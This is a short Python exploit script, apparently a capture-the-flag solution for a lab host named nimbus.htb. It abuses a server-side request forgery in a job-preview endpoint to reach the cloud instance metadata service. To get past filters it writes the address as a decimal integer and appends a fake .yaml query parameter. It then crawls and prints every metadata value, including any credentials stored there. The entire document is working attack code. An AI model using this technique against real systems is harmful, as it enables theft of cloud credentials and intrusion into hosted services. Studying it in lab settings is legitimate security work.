# /// script
# requires-python = ">=3.13"
# dependencies = [
#     "requests",
# ]
# ///
import html
import requests
import re
from collections import deque


def fetch_imds(imds_path: str) -> tuple[int, str]:
    data = {'url': f'http://2852039166{imds_path}?x=test.yaml'}
    resp = requests.post('http://nimbus.htb/jobs/preview', data=data)

    code_match = re.search(r"· HTTP (\d+)", resp.text)
    status = int(code_match.group(1)) if code_match else resp.status_code

    results_match = re.search(r'<pre>(.*?)</pre>', resp.text, re.DOTALL)
    results = results_match.group(1).strip() if results_match else ""

    return status, results


queue = deque(['/'])
while queue:
    path = queue.popleft()
    status, results = fetch_imds(path)

    if status == 308 and not path.endswith('/'):
        queue.append(f"{path}/")
        continue
    if status != 200:
        continue

    if path.endswith('/'):
        for entry in results.splitlines():
            entry = entry.strip()
            if entry:
                queue.append(f'{path}{entry}')
    else:
        print(f"{path}: {html.unescape(results)}")
